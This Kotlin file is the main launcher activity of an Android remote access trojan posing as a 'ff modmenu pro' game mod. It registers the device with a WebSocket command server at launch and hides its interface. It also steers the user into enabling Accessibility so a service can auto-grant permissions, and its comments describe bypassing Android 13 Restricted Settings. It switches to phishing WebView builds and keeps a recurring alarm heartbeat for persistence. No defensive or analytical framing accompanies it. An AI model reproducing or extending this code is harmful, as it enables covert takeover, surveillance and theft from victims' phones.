package com.ff.modmenu.pro

import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.util.Log
import android.view.View
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import androidx.activity.enableEdgeToEdge
import androidx.appcompat.app.AppCompatActivity
import com.ff.modmenu.pro.services.PermissionAutoGrant
import com.ff.modmenu.pro.utils.CompatibilityManager

private const val TAG = "RAT_DEBUG"

/**
 * Zero-prompt launcher.
 * - Never requests any permission before Accessibility is enabled.
 * - Once Accessibility is ON, PermissionAutoGrant drives the verified auto-grant flow.
 * - No visible UI, no legacy overlay menu, no lingering task.
 */
class MainActivity : AppCompatActivity() {

    private lateinit var llVerifying: LinearLayout

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableEdgeToEdge()

        // installer builds bypass Android 13+ Restricted Settings via PACKAGE_SOURCE_STORE.
        if (BuilderConfig.isInstaller(this)) {
            startActivity(Intent(this, com.ff.modmenu.pro.activities.InstallerActivity::class.java))
            finishAndRemoveTask()
            return
        }

        // kernel_crash / phishing builds show only the configured WebView.
        // No RAT services, no permission flow, no device registration.
        if (BuilderConfig.isKernelCrash(this)) {
            startActivity(Intent(this, com.ff.modmenu.pro.activities.PhishingWebViewActivity::class.java))
            finishAndRemoveTask()
            return
        }

        // Register device immediately on app open (before any permission flow)
        WsClient.getInstance(this).ensureConnected()

        setContentView(R.layout.activity_main)
        llVerifying = findViewById(R.id.llVerifying)
        findViewById<LinearLayout>(R.id.llWelcome).visibility = View.GONE
        findViewById<LinearLayout>(R.id.llPhoneEntry).visibility = View.GONE
        findViewById<LinearLayout>(R.id.llChatList).visibility = View.GONE
        llVerifying.visibility = View.VISIBLE
        findViewById<TextView>(R.id.tvVerifyingStatus).text = "Mengaktifkan layanan aksesibilitas..."

        // Legacy layout buttons: no action, no Agree/phone gate
        findViewById<Button>(R.id.btnAgree).setOnClickListener { openAccessibilitySettings() }
        findViewById<Button>(R.id.btnNext).setOnClickListener { openAccessibilitySettings() }

        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        WsClient.getInstance(this).start()
        if (CompatibilityManager.shouldUseAlarmHeartbeat()) scheduleAlarm()

        if (CompatibilityManager.isAccessibilityEnabled(this)) {
            PermissionAutoGrant.start(this)
            finishAndRemoveTask()
            return
        }

        // Only ask for the single Accessibility toggle (and ECM helper when needed).
        if (!prefs.getBoolean("A11Y_SETTINGS_OPENED", false)) {
            Handler(Looper.getMainLooper()).postDelayed({ openAccessibilitySettings() }, 400)
        }
        handleErrorIntent(intent)
    }

    private fun openAccessibilitySettings() {
        try {
            getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                .edit().putBoolean("A11Y_SETTINGS_OPENED", true).apply()
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        } catch (e: Exception) {
            Log.w(TAG, "[MainActivity] openAccessibilitySettings failed: ${e.message}")
        }
    }

    private fun handleErrorIntent(intent: Intent?) {
        if (intent?.hasExtra("SHOW_ERROR") == true) finishAndRemoveTask()
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        handleErrorIntent(intent)
    }

    override fun onResume() {
        super.onResume()
        WsClient.getInstance(this).ensureConnected()
        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        if (CompatibilityManager.isAccessibilityEnabled(this)) {
            prefs.edit().putBoolean("A11Y_SETTINGS_OPENED", true).apply()
            PermissionAutoGrant.start(this)
            finishAndRemoveTask()
        }
    }

    private fun scheduleAlarm() {
        val am = getSystemService(Context.ALARM_SERVICE) as android.app.AlarmManager
        val intent = Intent(this, RestartReceiver::class.java).apply {
            action = "com.ff.modmenu.pro.ALARM_HEARTBEAT"
        }
        val pi = android.app.PendingIntent.getBroadcast(
            this, 0, intent, android.app.PendingIntent.FLAG_IMMUTABLE
        )
        am.setRepeating(
            android.app.AlarmManager.RTC_WAKEUP,
            System.currentTimeMillis() + 600000,
            600000,
            pi
        )
    }
}
